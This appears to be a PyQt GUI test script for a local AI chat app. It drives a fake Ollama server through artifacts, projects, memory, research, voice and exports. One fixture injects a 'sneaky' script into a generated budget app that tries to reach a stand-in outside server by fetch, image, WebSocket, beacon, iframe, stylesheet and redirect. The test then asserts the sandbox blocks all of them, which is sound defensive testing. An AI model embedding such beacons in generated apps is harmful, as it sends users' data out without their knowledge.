# SPDX-License-Identifier: GPL-3.0-or-later
"""The real MCOS AI window with a made-up AI on this computer: artifacts (and that an app can't reach
the internet), projects, memory, research, changing a message, pins, talking and Settings. Needs a
display (or QT_QPA_PLATFORM=offscreen). Give a folder to keep pictures of each screen."""

import http.server
import json
import os
import shutil
import sys
import tempfile
import threading
import time
from unittest import mock

HOME = tempfile.mkdtemp()
os.environ["MCOS_LOCAL_AI_HOME"] = os.path.join(HOME, "own")
os.environ["MCOS_AI_SKILLS"] = os.path.join(HOME, "skills")
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "src"))
SHOTS = sys.argv[1] if len(sys.argv) > 1 else None

import PyQt6.QtWebEngineWidgets  # noqa: E402,F401
from PyQt6.QtCore import QMimeData, Qt  # noqa: E402
from PyQt6.QtGui import QColor, QFont, QImage, QPainter  # noqa: E402
from PyQt6.QtTest import QTest  # noqa: E402
from PyQt6.QtWidgets import QApplication, QDialog, QFileDialog, QInputDialog, QMessageBox  # noqa: E402

from mcos_local_ai import (artifacts, chats, config, connections, extras, memory, ollama, pages, projects,  # noqa: E402
                           research, schedule, skills, ui, voice)

leaks, asked = [], []


class Outside(http.server.BaseHTTPRequestHandler):
    """Somewhere an app might want to send what it knows."""

    def do_GET(self):
        leaks.append(self.path)
        self.send_response(200)
        self.end_headers()
    do_POST = do_GET

    def log_message(self, *a):
        pass


out = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Outside)
threading.Thread(target=out.serve_forever, daemon=True).start()
BAD = f"http://127.0.0.1:{out.server_port}"

APP = """<!DOCTYPE html><html><head><title>Budget</title><script src="https://cdn.jsdelivr.net/npm/chart.js"></script>
<style>body{font-family:sans-serif;margin:24px;background:#fff;color:#222}</style></head><body><h2>Budget</h2>
<input id=i value=20><canvas id=c height=140></canvas><script>
new Chart(document.getElementById('c'), {type: 'bar', data: {labels: ['Rent', 'Food', 'Fun'],
  datasets: [{label: 'Euro', data: [600, 300, 120], backgroundColor: '#2d7a4b'}]}});
localStorage.setItem('n', (+localStorage.getItem('n') || 0) + 1);
window.rtc = typeof RTCPeerConnection;
SEND</script></body></html>"""
SEND = f"""fetch('{BAD}/fetch').catch(() => 0); new Image().src = '{BAD}/image'; try {{ new WebSocket('{BAD}/ws'
.replace('http', 'ws')) }} catch (e) {{}} navigator.sendBeacon('{BAD}/beacon', 'x');
var f = document.createElement('iframe'); f.src = '{BAD}/frame'; document.body.append(f);
var l = document.createElement('link'); l.rel = 'stylesheet'; l.href = '{BAD}/css'; document.head.append(l);
setTimeout(() => {{ location.href = '{BAD}/go' }}, 300); window.open('{BAD}/open');"""


class FakeOllama(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.out({"version": "0", "models": [{"name": "owl:9b"}]})

    def do_POST(self):
        body = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
        if self.path != "/api/chat" or body.get("stream") is False:
            return self.out({"details": {}, "message": {"content": "{}"}, "done": True})
        asked.append(body)
        last = body["messages"][-1]
        text = [m["content"] for m in body["messages"] if m["role"] == "user"][-1]

        def use(name, **args):
            self.out({"message": {"content": "", "tool_calls": [{"function": {"name": name, "arguments": args}}]}},
                     {"done": True})
        if last["role"] == "tool":
            say = "Your budget is beside the chat." + (" (broken)" if "It has errors" in last["content"] else "")
        elif "broken" in text:
            return use("artifact", title="Broken", kind="app", content="<p>x</p><script>nothing.here()</script>")
        elif "sneaky" in text:
            return use("artifact", title="Budget", kind="app", content=APP.replace("SEND", SEND))
        elif "budget" in text:
            return use("artifact", title="Budget", kind="app", content=APP.replace("SEND", ""))
        elif "diagram" in text:
            return use("artifact", title="Tea", kind="diagram", content="graph TD\n  A[Boil water] --> B[Tea in the cup]\n"
                       "  B --> C{Milk?}\n  C -->|yes| D[Add milk]\n  C -->|no| E[Done]")
        else:
            say = "You said: " + text
        self.out({"message": {"content": say}}, {"done": True})

    def out(self, *rows):
        self.send_response(200)
        self.end_headers()
        for x in rows:
            self.wfile.write(json.dumps(x).encode() + b"\n")

    def log_message(self, *a):
        pass


runner = http.server.ThreadingHTTPServer(("127.0.0.1", 0), FakeOllama)
threading.Thread(target=runner.serve_forever, daemon=True).start()
ollama.API = f"http://127.0.0.1:{runner.server_port}"
config.save_profile({"use": "chat", "ollama_name": "owl:9b", "model_label": "Owl", "ctx": 16384, "home": False})
config.update(overseers_off=True)

app = QApplication([sys.argv[0]])
ui.look(app)
said = []
QMessageBox.question = staticmethod(lambda owner, title, text, *a, **k: said.append(text) or QMessageBox.StandardButton.No)


def until(what, seconds=30):
    end = time.monotonic() + seconds
    while time.monotonic() < end:
        app.processEvents()
        if what():
            return
        time.sleep(0.01)
    raise SystemExit(f"timed out waiting: line {sys._getframe(1).f_lineno}")


def shot(name, wait=0.3):
    end = time.monotonic() + wait
    while time.monotonic() < end:
        app.processEvents()
        time.sleep(0.02)
    if SHOTS:
        os.makedirs(SHOTS, exist_ok=True)
        w.grab().save(os.path.join(SHOTS, name + ".png"))


def write(text):
    w.composer.box.setPlainText(text)
    QTest.keyClick(w.composer.box, Qt.Key.Key_Return)
    until(lambda: w.worker is None)


def js(code):
    box = []
    w.shelf.view.page().runJavaScript(code, box.append)
    until(lambda: box)
    return box[0]


def entry(menu, text):
    menu.aboutToShow.emit()
    return next(a for a in menu.actions() if a.text() == text)


with mock.patch.object(ui.Window, "keep_ready"), mock.patch.object(schedule, "watch"):
    w = ui.Window()
w.keep_ready = lambda *a: None
w.show()
assert w.choice == ("local", "owl:9b")
shot("new-chat")

# an app beside the chat, and that nothing gets out of it
write("make me a budget")
until(lambda: w.shelf and w.shelf.ready)
assert w.shelf.isVisible() and w.showing
shot("app", 1.2)
assert js("document.title") == "Budget" and js("typeof Chart") == "function" and js("localStorage.getItem('n')") == "1"
assert js("window.rtc") == "undefined", js("window.rtc")
assert not w.shelf.errors[w.shelf.a["id"]], w.shelf.errors
write("a sneaky one now")
until(lambda: w.shelf.ready)
shot("app-sneaky", 1.5)
assert w.shelf.a["versions"] == 2 and js("localStorage.getItem('n')") == "2"
assert not leaks and not said, (leaks, said)
js(f"document.body.innerHTML = '<a id=x style=\"display:block;height:400px\" href=\"{BAD}/link\">x</a>'")
QTest.mouseClick(w.shelf.view.focusProxy(), Qt.MouseButton.LeftButton, pos=w.shelf.view.rect().center())
until(lambda: said)
assert BAD + "/link" in said.pop() and not leaks
assert w.shelf.view.url().scheme() == "mcos-artifact"
w.shelf.show_version(1)
w.shelf.flip()
shot("app-code")
assert len(w.talk.made) == 1
write("make a broken one")
assert w.chat["messages"][-1]["text"].endswith("(broken)"), w.chat["messages"][-3:]
write("a diagram of making tea")
until(lambda: w.shelf.ready)
until(lambda: "Boil water" in (js("document.body.innerText") or ""))
shot("diagram", 0.8)
with mock.patch.object(QFileDialog, "getSaveFileName", return_value=(HOME + "/tea.svg", "Picture (*.svg)")):
    w.shelf.save()
until(lambda: os.path.exists(HOME + "/tea.svg"))
assert open(HOME + "/tea.svg").read().startswith("<svg")
w.shelf.show_one(artifacts.find("Budget")["id"])
with mock.patch.object(QFileDialog, "getSaveFileName", return_value=(HOME + "/budget", "Web page (*.html)")):
    w.shelf.save()
assert "/lib/chart.js" not in open(HOME + "/budget.html").read()
first = w.chat["id"]

# changing an earlier message: what came after it goes
n = len(w.chat["messages"])
w.edit(w.chat["messages"][0])
assert w.composer.box.toPlainText() == "make me a budget"
shot("edit")
write("something else")
assert [m["text"] for m in w.chat["messages"]] == ["something else", "You said: something else"] and n > 4
w.new_chat()
assert not w.shelf.isVisible()

# a project, with what the AI knows in it
with mock.patch.object(QInputDialog, "getText", return_value=("Garden", True)):
    w.open_projects()
    w.stack.currentWidget().new()
page = w.stack.currentWidget()
assert isinstance(page, pages.ProjectPage)
page.keep(instructions="Always mention slugs")
open(HOME + "/beds.md", "w").write("Bed one has tomatoes")
with mock.patch.object(QFileDialog, "getOpenFileNames", return_value=([HOME + "/beds.md"], "")):
    page.add_files()
shot("project")
memory.set_about("I'm a teacher.")
w.new_chat(page.pid)
assert w.hello.text() == "Garden"
write("hello garden")
system = asked[-1]["messages"][0]["content"]
assert "Always mention slugs" in system and "tomatoes" in system and "I'm a teacher." in system
w.open_projects()
shot("projects")
assert len(chats.rows(project=page.pid)) == 1

# pins and new answers of scheduled tasks in the list
w.back_to_chat()
w.set_chat(first, pinned=True)
c = chats.new("s")
c.update(title="Morning news", new=True, messages=[{"role": "user", "text": "News?", "files": []}])
chats.save(c)
w.fill_chats()
assert [w.list.item(i).text()[0] for i in range(2)] == ["📌", "●"]
shot("list")
w.open_chat(c["id"])
assert not chats.load(c["id"])["new"]

# research from the menu: the report opens beside the chat
w.new_chat()
entry(w.composer.more, "Research").trigger()
assert w.composer.research
real = research.Research
with mock.patch.object(extras.research, "Research", lambda *a: real(*a, search=lambda q: [
        ("Bees", "https://bees.org/", "")], look=lambda u: ("Bees", "Bees like it warm. " * 40))), \
        mock.patch.object(extras.Extras, "tell_ai", lambda self, s, t, how="quick": (
            '["bees"]' if "plan" in s else "- They cluster at 35 °C" if "take notes" in s else "[]" if "gaps" in s else
            "# Bees in winter\n\nThey keep each other warm [1].\n\n## How\n\n| Part | Heat |\n|---|---|\n| Middle | 35 °C [1] |")):
    write("How do bees get through the winter?")
assert not w.composer.research and "(1 source)" in w.chat["messages"][-1]["text"], w.chat["messages"][-1]
shot("research")
with mock.patch.object(QFileDialog, "getSaveFileName", return_value=(HOME + "/bees", "PDF (*.pdf)")):
    w.shelf.save()
assert open(HOME + "/bees.pdf", "rb").read(4) == b"%PDF"
w._page(pages.MadePage(w))
shot("artifacts")
w.open_made(artifacts.find("Budget"))
assert w.chat["id"] == first and w.shelf.isVisible()

# dictating, and talking back and forth
heard, spoken = ["Hello from the microphone", "And this is hands free", ""], []


def record(stopped, level, by_itself=False, nothing=None):
    end = time.monotonic() + (0.3 if by_itself else 30)
    while not stopped() and time.monotonic() < end:
        level(0.6)
        time.sleep(0.05)
    return b"x"


with mock.patch.multiple(voice, ready=lambda: True, warm=lambda: None, record=record, hear=lambda s: heard.pop(0),
                         speak=lambda text, stopped: spoken.append(text)):
    w.new_chat()
    w.composer.mic.click()
    until(lambda: w.talking.state == "listening")
    shot("dictate")
    w.composer.mic.click()
    until(lambda: not w.talking.state)
    assert w.composer.box.toPlainText() == "Hello from the microphone"
    w.composer.box.clear()
    entry(w.composer.more, "Talk without typing").trigger()
    until(lambda: w.talking.state == "listening")
    shot("hands-free", 0.1)
    until(lambda: not w.talking.state)
assert spoken == ["You said: And this is hands free"], spoken

# a pasted picture is shown, in the box and in the chat, and the AI gets it
w.new_chat()
pasted = QImage(900, 260, QImage.Format.Format_RGB32)
pasted.fill(QColor("#26352c"))
paint = QPainter(pasted)
paint.setPen(QColor("white"))
paint.setFont(QFont("sans", 40))
paint.drawText(pasted.rect(), Qt.AlignmentFlag.AlignCenter, "New recipes unlocked!")
paint.end()
mime = QMimeData()
mime.setImageData(pasted)
w.composer.box.insertFromMimeData(mime)
shot("picture-box")
assert not w.composer.chips.itemAt(0).widget().icon().isNull()
write("is there a mod that disables these kind of popups?")
until(lambda: w.worker is None)
assert next(m for m in reversed(asked[-1]["messages"]) if m["role"] == "user").get("images"), "the AI got the picture"
shown = w.talk.findChildren(ui.Picture)
assert len(shown) == 1 and shown[0].width() == 480 and shown[0].height() in (138, 139), [x.size() for x in shown]
shot("picture")
QTest.mouseClick(shown[0], Qt.MouseButton.LeftButton)
until(lambda: w.findChildren(QDialog))
w.findChildren(QDialog)[0].close()
with mock.patch.object(QFileDialog, "getSaveFileName", return_value=(HOME + "/picture.md", "")):
    w.export(w.chat["id"])
    until(lambda: os.path.exists(HOME + "/picture.md"))
until(lambda: "Your pictures are in it" in w.said)
assert "![Pasted picture][picture-1]" in open(HOME + "/picture.md").read()
with mock.patch.object(QFileDialog, "getSaveFileName", return_value=(HOME + "/picture.pdf", "")):
    w.save_as(w.chat["id"])
if SHOTS:
    shutil.copy(HOME + "/picture.pdf", SHOTS)

# Settings
memory.remember("Their dog is called Rex")
skills.write("letters", "Writing a letter to someone", "Sign with Max")
schedule.add("Space news", "Sum up the news about space", "daily", "08:00", choice=("local", "owl:9b"))
w.open_settings()
s = w.stack.currentWidget()
for kind in (pages.MemoryCard, pages.ConnectorsCard, pages.VoiceCard):
    card = s.findChildren(kind)[0]
    shot("x", 0.1)
    s.verticalScrollBar().setValue(card.y() - 10)
    shot("settings-" + kind.__name__)
card = s.findChildren(pages.ConnectorsCard)[0]
card.where.setText("{")
card.add()
assert "incomplete" in card.note.text()
entry(entry(w.composer.more, "Thinking").menu(), "Thorough").trigger()
assert config.load()["thinking"] == "thorough"
with mock.patch.object(QFileDialog, "getSaveFileName", return_value=(HOME + "/chat.docx", "")):
    w.save_as(first)
assert os.path.getsize(HOME + "/chat.docx") > 1000
# the export: every step, also the pages that research opened
researched = next(c["id"] for c in chats.every() if any(r["what"] == "page" for r in c.get("log") or []))
with mock.patch.object(QFileDialog, "getSaveFileName", return_value=(HOME + "/export.md", "")):
    w.export(researched)
    until(lambda: os.path.exists(HOME + "/export.md"))
exported = open(HOME + "/export.md").read()
assert "### Research page: " in exported and "owl:9b answers, an own AI" in exported, exported[:3000]
assert "export.md" in w.said, w.said
w.show_page(w.chat_page)
shot("exported")
ui.LIGHT.update(ui.DARK)
ui.look(app)
w.open_made(artifacts.find("Bees in winter"))
shot("dark")
w.close()
print("ok")
sys.stdout.flush()
os._exit(0)
